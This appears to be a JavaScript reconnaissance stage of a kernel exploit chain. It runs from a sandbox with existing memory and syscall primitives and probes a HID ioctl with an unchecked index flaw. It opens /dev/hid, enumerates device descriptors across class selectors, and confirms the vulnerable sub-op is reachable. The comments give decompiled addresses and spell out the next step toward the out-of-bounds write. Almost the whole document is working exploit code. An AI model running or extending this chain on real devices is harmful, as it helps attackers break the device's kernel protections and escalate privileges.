// Finding 14 — /dev/hid ioctl 0xc0484851 reachability probe (step 1, NON-DESTRUCTIVE).
//
// F14 is an unchecked user index (arg+0x10) in cmd 0xc0484851 sub-op 2 ->
// *(int*)(endpoint+0x18+idx*4) read + write-back (14.22 0x80cf0f30:60/123, 13.60
// 0x80cd91c0, byte-identical). To reach the vulnerable deref sub-op 2 needs a VALID
// hid handle + a device-id matching a registered endpoint. This probe does NOT fire
// the OOB. It maps the prerequisite surface:
//
//  (A) sub-op 1 (handler 0x80c7b7d0 -> 0x80995f10): a handle-free, authid-ungated
//      ENUMERATOR. worker validates the class selector via a 16-entry table
//      (0x805b03d0, key 0x83bddaf0); an INVALID selector returns 0 with NO deref
//      (verified in decomp) so sweeping selectors 0..15 cannot crash. A valid class
//      copies out count*0x20-byte descriptors -> concrete device-ids for the endpoint.
//  (B) one sub-op 2 baseline with handle=0, idx=0: 0x80c7bb80 resolves handle 0,
//      finds nothing, takes the safe early-return (ret 0). Confirms the sub-op-2 path
//      is invokable from the sandbox without reaching (or crashing on) the deref.
//
// All copyout targets are zeroed stage buffers sized >= count*0x20. idx is 0 (in
// bounds). Nothing here writes kernel memory out of bounds. Swap over payload.js,
// lint with lint.sh, reopen the User's Guide. Beacons: F14 / F14SEL / F14DUMP.
//
// Namespaced (f14_*) to avoid clobbering chain globals; does NOT redeclare core.js
// names (O_RDWR). Fallback: restore payload.js from a .bak.

const F14_SYS_OPEN = 0x5;
const F14_SYS_IOCTL = 0x36;
const F14_HID_IOCTL = 0xc0484851;
const F14_NSEL = 16; // class selector table is 0x10 entries; >=16 are invalid anyway
const F14_COUNT = 16; // enumerate count (<= 0x10, bounded in handler)
const F14_OUTSZ = 0x200; // >= F14_COUNT * 0x20

function f14_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let f14 = null;

function poc_run() {
  const backing = native_context.stage.backing;

  const path = malloc(16);
  const nm = '/dev/hid';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  const open = f14_syscall(F14_SYS_OPEN, [path, O_RDWR, 0]);
  open.socket = true; // forward fd into arg0 of every {fd:true} call below

  const calls = [open];
  const sel = []; // {arg_off, out_off, selector}

  // (A) enumerate sweep, sub-op 1
  for (let s = 0; s < F14_NSEL; s++) {
    const arg = malloc(0x48);
    for (let i = 0; i < 0x48; i += 8) write64(arg + i, 0);
    write8(arg + 0x00, 1); // sub-opcode 1 (enumerate)
    write32(arg + 0x04, s); // class selector (param_1)
    write32(arg + 0x08, F14_COUNT); // count (param_3, <= 0x10)
    const out = malloc(F14_OUTSZ);
    for (let i = 0; i < F14_OUTSZ; i += 8) write64(out + i, 0);
    write64(arg + 0x40, out); // user copyout target (param_2)

    const call = f14_syscall(F14_SYS_IOCTL, [0, F14_HID_IOCTL, arg]);
    call.fd = true; // arg0 patched to the forwarded hid fd
    calls.push(call);
    sel.push({ arg_off: arg - backing, out_off: out - backing, selector: s });
  }

  // (B) sub-op 2 baseline: handle 0, idx 0 -> safe early-return, no deref
  const barg = malloc(0x48);
  for (let i = 0; i < 0x48; i += 8) write64(barg + i, 0);
  write8(barg + 0x00, 2); // sub-opcode 2 (the vulnerable path)
  write32(barg + 0x04, 0); // handle = 0 (resolves to nothing -> early return)
  write32(barg + 0x08, 1); // count = 1 (in [1,0x40])
  write32(barg + 0x10, 0); // idx = 0 (in bounds even if it proceeded)
  const bout = malloc(F14_OUTSZ);
  for (let i = 0; i < F14_OUTSZ; i += 8) write64(bout + i, 0);
  write64(barg + 0x40, bout);
  const bcall = f14_syscall(F14_SYS_IOCTL, [0, F14_HID_IOCTL, barg]);
  bcall.fd = true;
  calls.push(bcall);

  // slot map: 0 getpid, 1 open, 2..(1+NSEL) enumerate, last = baseline sub-op2
  f14 = {
    open_slot: 1,
    sel_first_slot: 2,
    base_slot: 2 + F14_NSEL,
    sel,
  };
  return calls;
}

function f14_hex(off, n) {
  let s = '';
  for (let i = 0; i < n; i++) {
    const b = stage_view.getUint8(off + i);
    s += (b < 16 ? '0' : '') + b.toString(16);
  }
  return s;
}

function poc_main() {
  if (!f14) {
    beacon('F14', 'state missing');
    flush_beacons();
    return;
  }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const fd = slot(f14.open_slot);
  const base_ret = slot(f14.base_slot);
  beacon('F14', `hid_open=${fd} subop2_baseline_ret=${base_ret}`);
  flush_beacons();

  if (fd < 0) {
    beacon('F14', 'VERDICT hid NOT openable from sandbox (open<0) — F14 unreachable here');
    flush_beacons();
    return;
  }

  const hits = [];
  for (let k = 0; k < f14.sel.length; k++) {
    const ret = slot(f14.sel_first_slot + k);
    const s = f14.sel[k].selector;
    beacon('F14SEL', `selector=${s} ret=${ret}`);
    if (ret >= 1) {
      hits.push(s);
      // dump the first two 0x20-byte descriptors for a valid class
      const dump = f14_hex(f14.sel[k].out_off, Math.min(0x40, ret * 0x20));
      beacon('F14DUMP', `selector=${s} n=${ret} desc=${dump}`);
    }
    if ((k & 7) === 7) flush_beacons();
  }
  flush_beacons();
  beacon(
    'F14',
    `VERDICT hid_open=${fd} subop1_valid_selectors=[${hits.join(',')}] ` +
      `subop2_path_ret=${base_ret} (0/small = invokable; next step = open a handle ` +
      `for a listed device-id, then sub-op 2 with small idx)`,
  );
  flush_beacons();
}
